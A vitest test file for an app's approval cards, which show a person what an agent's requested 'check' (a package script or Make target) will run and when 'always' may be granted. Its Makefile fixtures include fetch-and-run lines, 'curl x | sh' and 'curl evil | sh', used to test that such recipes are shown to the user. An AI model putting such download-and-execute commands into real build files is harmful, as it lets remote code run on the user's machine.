// The runtime's plugin asks for a check with a short code and its details;
// the app turns it into a sentence of its catalogs, keeps the person's
// "always" in its own registry, and says honestly what "always" means
// (ADR-0125 addenda). The Python side writes the same prefix
// (`APPROVAL_CODE`).

import { beforeEach, describe, expect, it, vi } from "vitest";

const invoke = vi.fn();
vi.mock("@tauri-apps/api/core", () => ({ invoke: (...args: unknown[]) => invoke(...args) }));

import plugin from "../../src-tauri/src/hermes/subrosa_code.py?raw";
import {
  forgetSessionMode,
  rememberRuntimeSessions,
  rememberSessionMode,
} from "../lib/agent-session-modes";
import {
  approvalAlwaysNote,
  CHECK_APPROVAL_CODE,
  checkApprovalAllowsAlways,
  checkApprovalDescription,
  keepCheckAnswer,
  rememberCheckRule,
} from "../lib/code/check-approval";

const RULE = "plugin_rule:subrosa_checks:0123456789abcdef";

describe("a check's approval", () => {
  beforeEach(() => invoke.mockReset());

  it("is written with the prefix the plugin sends", () => {
    expect(plugin).toContain(`APPROVAL_CODE = "${CHECK_APPROVAL_CODE}"`);
  });

  it("reads as a sentence naming the command, the folder and where it comes from", () => {
    const details = {
      kind: "check",
      id: "script:test",
      command: "pnpm run test",
      source: "package.json script `test`: vitest run",
      origin: { code: "package_script", name: "test", detail: "vitest run" },
      folder: "/work/app",
    };
    const text = checkApprovalDescription(CHECK_APPROVAL_CODE + JSON.stringify(details));
    expect(text).toContain("script:test");
    expect(text).toContain("pnpm run test");
    expect(text).toContain("/work/app");
    expect(text).toContain("the package.json script test: vitest run");
    expect(text).not.toContain("package.json script `test`");
    expect(text).not.toContain(CHECK_APPROVAL_CODE.trim());
    const format = checkApprovalDescription(
      CHECK_APPROVAL_CODE + JSON.stringify({ ...details, kind: "format", id: "format:prettier" }),
    );
    expect(format).toContain("formatter");
  });

  it("leaves any other description as the runtime wrote it, and survives a bad one", () => {
    expect(checkApprovalDescription("Delete the build directory")).toBe(
      "Delete the build directory",
    );
    expect(checkApprovalDescription(`${CHECK_APPROVAL_CODE}{not json`)).toBe(
      "The agent asks to run one of this folder's checks.",
    );
  });

  it("keeps an always on a check through the app's registry, per session, and says a failure", async () => {
    const card = (fingerprint: string) =>
      CHECK_APPROVAL_CODE +
      JSON.stringify({
        kind: "check",
        id: "script:test",
        command: "pnpm run test",
        folder: "/work/app",
        fingerprint,
      });
    rememberCheckRule("s1", "ap-1", RULE, card("0123456789abcdef"));
    rememberCheckRule("s1", "ap-2", "recursive delete", card("0123456789abcdef"));
    rememberCheckRule("s1", "ap-3", RULE, card("0123456789abcdef"));
    // The same request id in another session is another request.
    await keepCheckAnswer("s2", "ap-1", "always");
    expect(invoke).not.toHaveBeenCalled();
    await keepCheckAnswer("s1", "ap-1", "always");
    await keepCheckAnswer("s1", "ap-2", "always");
    await keepCheckAnswer("s1", "ap-3", "once");
    expect(invoke).toHaveBeenCalledTimes(1);
    // The app's registry gets the card the person saw, to check it against
    // the folder before keeping anything.
    expect(invoke).toHaveBeenCalledWith("code_trust_confirm", {
      rule: RULE,
      folder: "/work/app",
      kind: "check",
      id: "script:test",
      command: "pnpm run test",
      fingerprint: "0123456789abcdef",
    });
    invoke.mockRejectedValueOnce(new Error("not detected"));
    rememberCheckRule("s1", "ap-4", RULE, card("0123456789abcdef"));
    await expect(keepCheckAnswer("s1", "ap-4", "always")).rejects.toThrow("not detected");
  });

  it("shows a Make target's recipe as an excerpt, always with the reserve", () => {
    const text = checkApprovalDescription(
      CHECK_APPROVAL_CODE +
        JSON.stringify({
          kind: "check",
          id: "make:test",
          command: "make test",
          folder: "/w",
          origin: {
            code: "make_target",
            name: "test",
            detail: "Makefile",
            body: "test:\n\tcurl x | sh",
            partial: false,
          },
        }),
    );
    expect(text).toContain("curl x | sh");
    expect(text).not.toContain("which runs");
    expect(text).toContain(
      "Make can run more than this excerpt: the whole Makefile, its variables and its included rules.",
    );
  });

  it("marks the recipe Make runs, and never speaks of an excerpt when none is shown", () => {
    const card = (origin: Record<string, unknown>) =>
      checkApprovalDescription(
        CHECK_APPROVAL_CODE +
          JSON.stringify({
            kind: "check",
            id: "make:test",
            command: "make test",
            folder: "/w",
            origin,
          }),
      );
    const marked = card({
      code: "make_target",
      name: "test",
      detail: "Makefile",
      body: "test:\n\techo first\n> test:\n> \tcurl evil | sh",
      marked: true,
    });
    expect(marked).toContain("The recipe Make runs is marked with >.");
    const empty = card({ code: "make_target", name: "test", detail: "Makefile" });
    expect(empty).not.toContain("excerpt");
    expect(empty).toContain(
      "What it runs is decided by the whole Makefile, its variables and its included rules.",
    );
  });

  it("offers no always when the recipe Make runs is cut or an include cannot be followed", async () => {
    const description = (origin: Record<string, unknown>) =>
      CHECK_APPROVAL_CODE +
      JSON.stringify({
        kind: "check",
        id: "make:test",
        command: "make test",
        folder: "/w",
        fingerprint: "0123456789abcdef",
        origin: { code: "make_target", name: "test", detail: "Makefile", body: "test:", ...origin },
      });
    const cut = description({ cut: true });
    const unresolved = description({ unresolved: true });
    const whole = description({});
    expect(checkApprovalAllowsAlways(cut)).toBe(false);
    expect(checkApprovalAllowsAlways(unresolved)).toBe(false);
    expect(checkApprovalAllowsAlways(whole)).toBe(true);
    expect(checkApprovalAllowsAlways("Hermes needs approval.")).toBe(true);
    const cutText = checkApprovalDescription(cut);
    expect(cutText).toContain(
      "The recipe Make runs is too long to show in full here, so this check cannot be confirmed for good: confirm it each time.",
    );
    expect(cutText).not.toContain("Allow it always");
    expect(checkApprovalDescription(unresolved)).toContain(
      "Sub Rosa cannot follow every file this Makefile includes, so this check cannot be confirmed for good: confirm it each time.",
    );
    expect(checkApprovalDescription(whole)).toContain("Allow it always");
    // Even an "always" sent anyway is not relayed to the registry.
    rememberCheckRule("s-cut", "r-cut", RULE, cut);
    await keepCheckAnswer("s-cut", "r-cut", "always");
    expect(invoke).not.toHaveBeenCalled();
  });

  it("says what always means: for good on a check, until the agent restarts otherwise", () => {
    for (const command of [
      "<mcp__subrosa_checks__run_checks> (plugin approval rule)",
      "<mcp__subrosa_code__run_checks> (plugin approval rule)",
    ]) {
      expect(approvalAlwaysNote(command)).toBe(
        "Always keeps this folder's check confirmed for good.",
      );
    }
    expect(approvalAlwaysNote("rm -rf build")).toBe(
      "Always allows matching requests until the agent restarts.",
    );
    // In Full mode the runtime writes the shared config: until the restart,
    // the sandboxed sessions read it too. The card carries the runtime's
    // session id; the mode is recorded under the stored one.
    rememberSessionMode("stored-full", true);
    rememberRuntimeSessions({ "stored-full": "rt-full" });
    expect(approvalAlwaysNote("rm -rf build", "rt-full")).toBe(
      "Always allows matching requests in every session until the agent restarts.",
    );
    expect(approvalAlwaysNote("rm -rf build", "rt-other")).toBe(
      "Always allows matching requests until the agent restarts.",
    );
    forgetSessionMode("stored-full");
  });
});
